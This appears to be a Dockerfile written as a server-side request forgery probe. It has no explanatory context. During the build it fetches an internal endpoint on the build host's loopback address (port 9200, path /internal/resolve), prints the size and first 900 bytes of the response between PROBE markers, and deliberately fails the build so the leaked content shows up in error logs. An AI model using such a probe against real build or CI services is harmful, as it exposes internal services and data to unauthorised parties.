# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/resolve?_cb=903363971 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 900 /out 2>&1; echo; echo PROBE_END; exit 1'
